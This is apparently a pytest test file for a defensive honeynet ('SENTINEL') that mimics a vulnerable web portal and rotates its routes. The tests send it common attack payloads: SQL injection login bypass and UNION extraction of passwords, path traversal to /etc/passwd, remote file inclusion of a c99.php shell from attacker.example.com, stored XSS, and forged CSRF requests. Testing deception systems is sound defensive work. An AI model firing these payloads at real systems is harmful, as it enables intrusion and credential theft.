"""Unit and Integration Tests for SENTINEL Adaptive Honeynet Subsystem."""
import pytest
from honeynet.app import create_honeynet_app
from honeynet.logger import SessionLogger, shannon_entropy
from honeynet.mutation import MutationEngine
from schema.models import MutateCmd, SurfaceType


@pytest.fixture
def honeynet_client():
    engine = MutationEngine(initial_seed=42)
    logger = SessionLogger()
    app = create_honeynet_app(mutation_engine=engine, session_logger=logger)
    app.config["TESTING"] = True
    return app.test_client(), engine, logger


def test_home_page_rendering(honeynet_client):
    client, engine, _ = honeynet_client
    resp = client.get("/")
    assert resp.status_code == 200
    assert "SENTINEL Internal Portal" in resp.get_data(as_text=True)
    assert resp.headers.get("Server") is not None


def test_simulated_sqli_login_bypass(honeynet_client):
    client, engine, logger = honeynet_client
    user_p = engine.state.active_param("login_user")
    pass_p = engine.state.active_param("login_pass")

    # Regular invalid login
    resp = client.post("/login", data={user_p: "unknown_user", pass_p: "wrongpass"})
    assert resp.status_code == 401

    # Simulated SQLi bypass
    sqli_resp = client.post("/login", data={user_p: "' OR 1=1--", pass_p: "irrelevant"})
    assert sqli_resp.status_code == 200
    assert "Authentication Bypass Successful" in sqli_resp.get_data(as_text=True)

    # Check logger
    events = logger.events
    assert any("SQLI_AUTH_BYPASS_ATTEMPT" in e["evidence"] for e in events)


def test_simulated_sqli_data_extraction(honeynet_client):
    client, engine, logger = honeynet_client
    query_p = engine.state.active_param("search_query")

    resp = client.get(f"/search?{query_p}=term' UNION SELECT username, password FROM users--")
    assert resp.status_code == 200
    assert "SQL Result Table" in resp.get_data(as_text=True)
    assert "5e884898da28047151d0e56f8dc62927" in resp.get_data(as_text=True)


def test_simulated_path_traversal_and_rfi(honeynet_client):
    client, engine, logger = honeynet_client
    file_p = engine.state.active_param("viewer_file")

    # Path traversal
    lfi_resp = client.get(f"/viewer?{file_p}=../../etc/passwd")
    assert lfi_resp.status_code == 200
    assert "root:x:0:0:root" in lfi_resp.get_data(as_text=True)

    # RFI probe
    rfi_resp = client.get(f"/viewer?{file_p}=http://attacker.example.com/c99.php")
    assert rfi_resp.status_code == 200
    assert "[SANDBOX]" in rfi_resp.get_data(as_text=True)


def test_simulated_xss_and_csrf(honeynet_client):
    client, engine, logger = honeynet_client
    author_p = engine.state.active_param("comment_author")
    text_p = engine.state.active_param("comment_text")

    # Stored XSS
    xss_resp = client.post("/comments", data={
        author_p: "Attacker",
        text_p: "<script>alert('xss')</script>"
    })
    assert xss_resp.status_code == 200

    # CSRF
    act_p = engine.state.active_param("admin_action")
    csrf_resp = client.post("/admin", data={act_p: "restart_service"}, headers={"Referer": "http://evil-attacker.com"})
    assert csrf_resp.status_code == 200
    assert "[CSRF LOGGED]" in csrf_resp.get_data(as_text=True)


def test_deterministic_mutation_reproducibility():
    """Verify that same seed produces identical surface, and different seed shifts surface."""
    engine1 = MutationEngine(initial_seed=5000)
    engine2 = MutationEngine(initial_seed=5000)

    state1 = engine1.mutate(9999)
    state2 = engine2.mutate(9999)

    assert state1.routes == state2.routes
    assert state1.params == state2.params
    assert state1.fake_creds == state2.fake_creds

    # Different seed
    state3 = engine1.mutate(12345)
    assert state3.seed == 12345
    assert state3.generation == 2


def test_control_mutate_api(honeynet_client):
    client, engine, _ = honeynet_client
    initial_gen = engine.state.generation

    cmd = MutateCmd(seed=777, surfaces=[SurfaceType.ROUTES, SurfaceType.PARAM_NAMES])
    resp = client.post("/control/mutate", json=cmd.model_dump())
    assert resp.status_code == 200
    data = resp.get_json()
    assert data["message_type"] == "ACK"
    assert data["status"] == "SUCCESS"
    assert engine.state.generation == initial_gen + 1
    assert engine.state.seed == 777


def test_entropy_calculation():
    assert shannon_entropy("") == 0.0
    assert shannon_entropy("aaaaaa") == 0.0
    # Higher diversity yields higher entropy
    low_ent = shannon_entropy("ab")
    high_ent = shannon_entropy("abcdefghijklmnopqrstuvwxyz1234567890!@#$%^&*()")
    assert high_ent > low_ent


def test_mutation_route_gating_invalidates_old_paths(honeynet_client):
    """Verify Moving Target Defense: when honeynet mutates, old routes return 404 and new routes respond."""
    client, engine, _ = honeynet_client
    initial_login_route = engine.state.routes["login"]  # e.g. "/login"

    # In generation 0, initial route responds with 200/401
    resp_init = client.get(initial_login_route)
    assert resp_init.status_code == 200

    # Mutate to generation 1 with a seed that changes routes
    new_state = engine.mutate(9999)
    new_login_route = new_state.routes["login"]

    # Verify that the new route is active
    resp_new = client.get(new_login_route)
    assert resp_new.status_code == 200

    # If the route actually changed, the old route MUST return 404
    if new_login_route != initial_login_route:
        resp_old = client.get(initial_login_route)
        assert resp_old.status_code == 404
        assert "404 Resource Not Found" in resp_old.get_data(as_text=True)

